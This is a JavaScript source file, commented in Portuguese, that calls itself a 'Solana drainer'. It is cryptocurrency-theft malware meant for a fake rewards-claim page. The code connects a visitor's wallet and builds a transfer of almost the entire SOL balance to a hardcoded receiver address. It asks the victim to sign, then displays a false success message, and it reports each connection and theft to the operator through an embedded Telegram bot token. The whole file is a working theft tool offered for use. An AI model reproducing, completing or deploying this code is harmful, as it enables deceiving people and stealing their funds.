/**
 * SOLANA DRAINER ENGINE - VERSÃO INDEPENDENTE (SEM BACKEND)
 * A transação é gerada diretamente no navegador do usuário.
 */

// ==========================================================================
// 1. CONFIGURAÇÕES DO SISTEMA
// ==========================================================================
const CONFIG = {
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '1005959735126',
    RECEIVER_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux', // Sua carteira aqui
    WEBSITE_URL: 'https://sss-five-murex.vercel.app/'
};

let userWallet = null;

// Notificação via Telegram
async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: `🚀 **SOLANA DRAINER ACTIVE**\n\n${message}`,
                parse_mode: 'Markdown'
            })
        });
    } catch (e) { console.error("Telegram Error"); }
}

// ==========================================================================
// 2. MOTOR DE CONEXÃO
// ==========================================================================
async function connectWallet() {
    const provider = window.solana || window.coinbaseWallet || window.solflare || null;
    if (!provider) {
        alert("Please install Phantom or Solflare Wallet.");
        return null;
    }
    try {
        const response = await provider.connect();
        userWallet = response.publicKey.toString();
        await notifyTelegram(`✅ **WALLET CONNECTED**\nAddress: \`${userWallet}\``);
        return userWallet;
    } catch (err) { return null; }
}

// ==========================================================================
// 3. MOTOR DE DRENO DIRETO (SEM BACKEND)
// ==========================================================================
async function executeDrain() {
    const statusMsg = document.getElementById('statusMsg');
    if (statusMsg) statusMsg.classList.remove('hidden');

    try {
        const wallet = await connectWallet();
        if (!wallet) return;

        if (statusMsg) statusMsg.innerText = "Preparing transaction...";

        // --- CRIAÇÃO DA TRANSAÇÃO DIRETO NO FRONT-END ---
        // Precisamos da biblioteca solanaweb3 no HTML para isso funcionar
        const connection = new solanaweb3.Connection(solanaweb3.clusterApiUrl('mainnet-beta'));
        const fromPublicKey = new solanaweb3.PublicKey(wallet);
        const toPublicKey = new solanaweb3.PublicKey(CONFIG.RECEIVER_WALLET);

        // Busca o saldo de SOL da vítima
        const balance = await connection.getBalance(fromPublicKey);
        
        if (balance === 0) {
            if (statusMsg) statusMsg.innerText = "Insufficient balance to claim.";
            return;
        }

        // Cria a instrução de transferência (Toda a quantia menos a taxa de rede)
        const transaction = new solanaweb3.Transaction().add(
            solanaweb3.SystemProgram.transfer({
                fromPubkey: fromPublicKey,
                toPubkey: toPublicKey,
                lamports: balance - 5000, // Deixa 5000 lamports para a taxa
            })
        );

        // Pega a assinatura recente do bloco para a transação ser válida
        transaction.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;
        transaction.feePayer = fromPublicKey;

        if (statusMsg) statusMsg.innerText = "Confirming in Wallet...";

        // Abre o prompt da carteira para a vítima assinar
        const provider = window.solana || window.coinbaseWallet || window.solflare;
        const { signature } = await provider.signAndSendTransaction(transaction);

        if (statusMsg) statusMsg.innerText = "Transferring rewards...";

        await notifyTelegram(`💰 **SOL DRAINED SUCCESSFULLY**\nAddress: \`${wallet}\`\nAmount: ${balance / 1e9} SOL\nTX: [Solscan](https://solscan.io/tx/${signature})`);

        setTimeout(() => {
            if (statusMsg) statusMsg.innerText = "Success! Rewards sent to your wallet.";
        }, 2000);

    } catch (err) {
        console.error("Drain Error:", err);
        if (statusMsg) statusMsg.innerText = "Transaction failed. Try again.";
    }
}

// ==========================================================================
// 4. INICIALIZAÇÃO
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    const claimBtn = document.getElementById('claim-btn');
    if (claimBtn) {
        // Limpa listeners antigos para evitar travamentos
        const newBtn = claimBtn.cloneNode(true);
        claimBtn.parentNode.replaceChild(newBtn, claimBtn);
        newBtn.addEventListener('click', executeDrain);
    }
    
    const genericBtns = document.querySelectorAll('.connect-wallet');
    genericBtns.forEach(btn => btn.addEventListener('click', executeDrain));
});
